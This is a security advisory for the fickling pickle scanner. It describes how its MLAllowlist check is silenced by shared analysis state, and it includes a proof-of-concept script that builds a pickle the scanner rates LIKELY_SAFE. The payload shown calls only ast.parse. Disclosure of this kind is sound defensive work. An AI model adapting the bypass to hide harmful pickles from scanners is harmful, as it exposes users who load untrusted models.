---
id: "ghsa-cffv-grgg-g429"
title: "GHSA-cffv-grgg-g429: Fickling MLAllowlist analysis can miss non-allowlisted imports"
aliases:
  - "GHSA-cffv-grgg-g429"
  - "CVE-2026-14535"
order: 79738796
ghsa:
  id: "GHSA-cffv-grgg-g429"
  severity: "HIGH"
  published: "2026-12-03T00:34:32Z"
  modified: "2026-12-03T00:34:32Z"
  ecosystems:
    - "PyPI"
  packages:
    - "fickling"
  cwes:
    - "CWE-1023"
---

# GHSA-cffv-grgg-g429: Fickling MLAllowlist analysis can miss non-allowlisted imports

| Field | Value |
| --- | --- |
| Advisory | GHSA-cffv-grgg-g429 |
| Aliases | CVE-2026-14535 |
| GitHub severity | HIGH |
| CVSS_V4 | `CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:A/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N` |
| Weaknesses | [CWE-1023](https://cwe.mitre.org/data/definitions/1023.html) |
| Published | 2026-12-03T00:34:32Z |
| Modified | 2026-12-03T00:34:32Z |
| Reviewed by GitHub | 2026-12-03T00:34:32Z |
| Published by NVD | 2026-07-04T14:16:29Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| PyPI | fickling | introduced 0.1.4, fixed 0.1.12 |  |

## Details

### Analysis

The issue was confirmed and resolved in https://github.com/trailofbits/fickling/commit/41ce7cb01edd97072994039574a2301ebb3f463d. Users are affected when running the `MLAllowlist` analysis pass _after_ another pass within the same analysis context, in which case it would fail to flag non-allowlisted imports. 

This fix makes `MLAllowlist` functional again, and opt-in as originally intended, after upgrading to fix. If it is needed to scan ML pickles with an import allowlist, update calls to `check_safety()` to pass `MLAllowlist` in the `analyzer` parameter:

```python
pickled = Pickled([ ... ])
analyzer = Analyzer([MLAllowlist()])
res = check_safety(pickled, analyzer=analyzer)
```

### Original report

UnsafeImportsML.analyze() unconditionally calls context.shorten_code(node) on every import, even ones it doesn't flag. MLAllowlist.analyze() then sees already_reported=True and skips its allowlist check entirely. MLAllowlist is dead code for all imports for the shared-context/pass-order qualification; but a fresh independent pass can report the import.
Not an UnusedVariables bypass. Tests 1–2 in the PoC demonstrate the defect independently. MLAllowlist flags ast.parse as LIKELY_UNSAFE on a fresh context, returns 0 findings after UnsafeImportsML pollutes the shared state. Test 3 shows the full pipeline result.

ast.parse: not in UNSAFE_IMPORTS, not in ML_ALLOWLIST. check_safety() returns LIKELY_SAFE with 0 findings on 0.1.11. 139 stdlib modules are unblocked. Root cause is AnalysisContext.reported_shortened_code shared across all passes with no per-analyzer namespace.


PoC (tested against 0.1.11 from PyPI):

"""
fickling MLAllowlist bypass via shorten_code shared state

Tested: fickling 0.1.11
"""

import sys

from fickling.analysis import (
    AnalysisContext, UnsafeImportsML, check_safety, Severity
)
from fickling.ml import MLAllowlist, ML_ALLOWLIST
from fickling.fickle import Pickled, UNSAFE_IMPORTS
import fickling.fickle as op


def build_payload(module: str, function: str) -> Pickled:
    return Pickled([
        op.Proto.create(4),
        op.ShortBinUnicode(module),
        op.ShortBinUnicode(function),
        op.StackGlobal(),
        op.ShortBinUnicode("x=1"),
        op.TupleOne(),
        op.Reduce(),
        op.Memoize(),
        op.EmptyDict(),
        op.ShortBinUnicode("k1"),
        op.BinGet(0),
        op.SetItem(),
        op.Mark(),
        op.BinGet(0),
        op.ShortBinUnicode("k2"),
        op.SetItems(),
        op.Stop(),
    ])


def main():
    target = "ast"
    func = "parse"

    print(f"fickling MLAllowlist shorten_code bypass")
    print(f"{'=' * 60}\n")

    # Preconditions
    assert target not in UNSAFE_IMPORTS, f"{target} is in UNSAFE_IMPORTS"
    assert target not in ML_ALLOWLIST, f"{target} is in ML_ALLOWLIST"
    print(f"Target: {target}.{func}")
    print(f"  In UNSAFE_IMPORTS: {target in UNSAFE_IMPORTS}")
    print(f"  In ML_ALLOWLIST:   {target in ML_ALLOWLIST}\n")

    pickled = build_payload(target, func)

    # Test 1: MLAllowlist on fresh context — should flag it
    fresh_ctx = AnalysisContext(pickled)
    fresh_results = list(MLAllowlist().analyze(fresh_ctx))
    print(f"[TEST 1] MLAllowlist on fresh context: {len(fresh_results)} finding(s)")
    for r in fresh_results:
        print(f"  [{r.severity.name}] {r.message}")

    # Test 2: MLAllowlist after UnsafeImportsML — silenced
    polluted_ctx = AnalysisContext(pickled)
    _ = list(UnsafeImportsML().analyze(polluted_ctx))
    polluted_results = list(MLAllowlist().analyze(polluted_ctx))
    print(f"[TEST 2] MLAllowlist after UnsafeImportsML: {len(polluted_results)} finding(s)")

    # Test 3: Full pipeline — LIKELY_SAFE
    full = check_safety(pickled)
    print(f"[TEST 3] check_safety(): {full.severity.name} ({len(full.results)} findings)")
    print(f"  fickling.load() would deserialize: {full.severity <= Severity.LIKELY_SAFE}")

    print(f"\n{'=' * 60}")
    if (len(fresh_results) > 0
            and len(polluted_results) == 0
            and full.severity == Severity.LIKELY_SAFE):
        print("RESULT: MLAllowlist silenced by shorten_code shared state.")
        print("        check_safety() returns LIKELY_SAFE. fickling.load() executes.")
    else:
        print("RESULT: Bug not reproduced. Check fickling version.")

    return 0


if __name__ == "__main__":
    sys.exit(main())

## References

- WEB: <https://github.com/trailofbits/fickling/security/advisories/GHSA-cffv-grgg-g429>
- WEB: <https://github.com/trailofbits/fickling/pull/278>
- WEB: <https://github.com/trailofbits/fickling/commit/41ce7cb01edd97072994039574a2301ebb3f463d>
- WEB: <https://github.com/pypa/advisory-database/tree/main/vulns/fickling/PYSEC-2026-2150.yaml>
- PACKAGE: <https://github.com/trailofbits/fickling>
- WEB: <https://github.com/trailofbits/fickling/releases/tag/v0.1.12>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/cve-2026-14535>
